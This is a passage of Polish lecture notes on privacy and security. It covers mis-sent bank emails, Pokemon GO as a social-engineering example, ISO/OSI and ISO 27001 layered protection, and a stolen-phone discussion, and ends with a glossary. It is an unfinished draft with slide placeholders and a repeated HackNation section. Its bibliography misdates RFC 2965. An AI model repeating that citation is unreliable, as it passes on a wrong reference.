- **Informatycy** – mogli zablokować taką możliwość na serwerze pocztowym

**[WSTAW SLIDE 200]**

Slajd 200 pokazuje maila z BZ WBK z widocznymi adresami odbiorców – błąd podobny do Idea Banku.

### 9.4. Przykład: HackNation i Pokemon GO

Wykład wspomina o **HackNation** – polskim hackathonie, gdzie było 1700 osób, 300 zespołów, wykorzystanie polskiego modelu językowego AI.

**Przykład idealny czynnika ludzkiego: Pokemon GO**
- **Gra w rzeczywistości rozszerzonej** – gracze biegają po świecie, łapią pokemony
- **Gracze robią zdjęcia w miejscach, gdzie Google Street View nie zagląda**
- **Ktoś mógłby wykorzystać grę do rekrutacji nieświadomych agentów** – "złóż zdjęcie tego budynku, dostaniesz 100 punktów"

**[WSTAW SLIDE 197]**

Slajd 197 (ponownie) – typ **"Wesołek"** (miłośnik filmów komediowych) idealnie pasuje do takiej gry. Jego naturalna ciekawość i chęć zdobywania punktów mogą być wykorzystane do **nieświadomego szpiegowania**.

---

## SEKCJA 10: NORMY I MODELE BEZPIECZEŃSTWA

### 10.1. Model ISO/OSI i warstwowość zabezpieczeń

Wykład kończy się na **modelu ISO/OSI** – 7 warstwowym modelu komunikacji sieciowej. Podkreśla, że **zabezpieczenia powinny być wdrażane na wszystkich warstwach**, nie tylko na warstwie aplikacji (7).

**[WSTAW SLIDE 212]**

Slajd 212 przedstawia **diagram zależności w zarządzaniu ryzykiem** zgodnie z **PN-ISO/IEC 27001**:
- **Podatność + Zagrożenie = Ryzyko**
- **Zabezpieczenia redukują ryzyko**
- **Wartość informacji określa, jakie zabezpieczenia są wymagane**

### 10.2. Usługi bezpieczeństwa w modelu OSI

**[WSTAW SLIDE 213]**

Slajd 213 pokazuje **usługi bezpieczeństwa** zgodnie z normą:
- **Uwierzytelnianie tożsamości hosta** – warstwa 3-4 (sieciowa/transportowa)
- **Poufność trybu połączeniowego/bezpołączeniowego** – szyfrowanie
- **Integralność danych** – wykrywanie modyfikacji
- **Niezaprzeczalność pochodzenia/doreczenia** – proof of origin/delivery

**Zasada**: Implementowanie zabezpieczeń tylko na jednej warstwie jest niewystarczające. **Podatność na dowolnej warstwie** może doprowadzić do incydentu.

---

## SEKCJA 11: CASE STUDY I DYSKUSJE INTERAKTYWNE

### 11.1. Dyskusja na koniec wykładu: skradziony smartfon

Wykład kończy się **pytaniem interaktywnym**: Co zrobić, gdy smartfon z pełną tożsamością cyfrową zostanie skradziony?

**Student 1:** Przez "Find My" oznaczam jako skradziony – zablokowany permanentnie przez Apple

**Student 2:** Przez konto Google też można zablokować (Android)

**Pytanie:** Na czym logujesz się, żeby to zrobić?
- **Przeglądarka na komputerze** – ale czy to bezpieczne?
- **Osoba trzecia** – ale musisz jej zaufać i podać hasło

**Propozycja wykładowcy:** **Drugi czynnik autoryzacji** – posiadanie dwóch urządzeń (np. telefon + zegarek) zmniejsza ryzyko. Zgubienie dwóch urządzeń jest znacznie trudniejsze.

**Koszt vs. korzyść:**
- **eSIM w zegarku** – 9 zł/miesiąc (dla studenta to dwa piwa)
- **Koszty tabletek na uspokojenie** – gdy ktoś wyda Twoje pieniądze

### 11.2. HackNation i AI

Wspomnienie o **HackNation** – polskim hackathonie gdzie:
- Było **1700 uczestników**
- **300 zespołów** tworzyło projekty
- **170 Access Pointów** włączonych pod jednym blaszakiem w markecie
- Możliwość korzystania z **polskiego modelu językowego AI**

**[WSTAW SLIDE 197]**

Slajd 197 (ponownie) – typ **"Operator szalonej matrycy"** idealnie pasuje do tego scenariusza: ktoś kto robi **masowe kopie, wielokrotne nagrywanie**, może nieświadomie nasłuchiwać wszystkiego.

---

## PODSUMOWANIE I WNIOSKI KOŃCOWE

### Główne tezy wykładu:

1. **Dane to nowe złoto** – są towarem strategicznym, który można wielokrotnie sprzedawać i wykorzystywać. Różnica między ceną czekolady dla różnych klientów może być traktowana jako **sprzedaż danych**.

2. **Real Time Bidding** to aukcja, w której **użytkownik jest towarem**. W 200 ms jego profil jest analizowany i sprzedawany reklamodawcom. Cały ekosystem (DSP, SSP, DMP) działa niezależnie od niego.

3. **Ciasteczka to nie tylko HTTP** – trackery to również DNS cookies, 1-pikselowe GIF-y, fingerprinting. Nawet najbardziej wrażliwe strony (rządowe, medyczne) zawierają trackery komercyjne.

4. **Socjotechnika działa na 6 fundamentalnych regułach** – wzajemność, konsekwencja, dowód społeczny, sympatia, autorytet, niedostępność/wartość. Każdy jest podatny, ale świadomość mechanizmów pomaga się bronić.

5. **Czynnik ludzki to największe ryzyko** – nawet najlepsze zabezpieczenia techniczne nie pomogą, jeśli pracownik:
   - Zostanie zmanipulowany (socjotechnika)
   - Popełni błąd (niewłaściwe ustawienia)
   - Zostanie wykorzystany jako nieświadomy agent (Pokemon GO)

6. **Bezpieczeństwo wymaga warstwowości** – model ISO/OSI pokazuje, że zabezpieczenia tylko na warstwie aplikacji (7) są niewystarczające. Podatność na jakiejkolwiek warstwie może prowadzić do incydentu.

7. **Jutro już jest dzisiaj** – prognozy z 2018-2019 roku o indywidualnych cenach i KSeF sprawdziły się. **E-paragon** już funkcjonuje, a systemy państwowe mają coraz większy wgląd w dane obywateli.

### Rekomendacje dla przyszłych specjalistów:

- **Uczciwość wobec użytkownika** – jeśli projektujesz system, bądź transparentny w zakresie zbieranych danych
- **Minimalizacja danych** – zbieraj tylko to, co absolutnie niezbędne
- **Security by design** – projektuj z bezpieczeństwem od początku, nie jako dodatek
- **Warstwowość zabezpieczeń** – nie polegaj na jednej technologii
- **Edukacja czynnika ludzkiego** – treningi z socjotechniki dla wszystkich pracowników
- **Zero trust** – nie ufaj nikomu i niczemu, weryfikuj każde żądanie

### Ostatnia myśl:

**"Byliśmy w sieci wcześniej, niż powstało to pojęcie"** – wykładowca podkreśla, że technologia wyprzedza regulacje i świadomość społeczną. My jako przyszła kadra techniczna musimy **trzymać rękę na pulsie** i nie tylko implementować rozwiązania, ale też **walczyć o prawa użytkowników** i **transparentność systemów**.

**[WSTAW SLIDE 194]**

Slajd 194 (ponownie) – pełny schemat zagrożeń pokazuje, że bezpieczeństwo to nie tylko technologia, ale **cały ekosystem: ludzie, procedury, technologia, prawo**.

---

## BIBLIOGRAFIA I ŹRÓDŁA

Wykład wspomina i pokazuje:
1. **RFC 2965** – HTTP State Management Mechanism (2011)
2. **RFC 7873** – DNS Cookies (2016)
3. **PN-ISO/IEC 27001** – System zarządzania bezpieczeństwem informacji
4. **Prawo autorskie** – art. 116 ust. 1 i 4
5. **Ordynacja podatkowa** – art. 193a §2
6. **HackNation** – polski hackathon
7. **Niebezpiecznik.pl** – polski portal o bezpieczeństwie
8. **Gemius** – polski broker danych
9. **Lex Superior** – kancelaria wysyłająca wezwania BitTorrent

---

## SŁOWNICZEK KLUCZOWYCH POJĘĆ

**Big Data** – ogromne zbiory danych, których przetwarzanie wymaga zaawansowanych narzędzi

**Real Time Bidding (RTB)** – aukcja reklam w czasie rzeczywistym, gdzie profil użytkownika jest sprzedawany

**DSP (Demand Side Platform)** – platforma popytu, kupująca powierzchnię reklamową

**SSP (Supply Side Platform)** – platforma podaży, sprzedająca powierzchnię reklamową

**DMP (Data Management Platform)** – platforma zarządzania danymi użytkowników

**Cookie Syncing** – synchronizacja identyfikatorów użytkownika między platformami

**JPK (Jednolity Plik Kontrolny)** – polski system raportowania podatkowego

**KSeF (Krajowy System e-Faktur)** – polski system e-fakturowania w czasie rzeczywistym

**Phishing** – atak polegający na podszywaniu się pod zaufaną instytucję

**Vishing** – phishing głosowy (przez telefon)

**Deepfake** – syntetyczne media, fałszowanie wideo/audio

**CVE (Common Vulnerabilities and Exposures)** – baza podatności

**ISO/OSI** – 7-warstwowy model komunikacji sieciowej

**Zero Trust** – model bezpieczeństwa zakładający brak zaufania domyślnego

---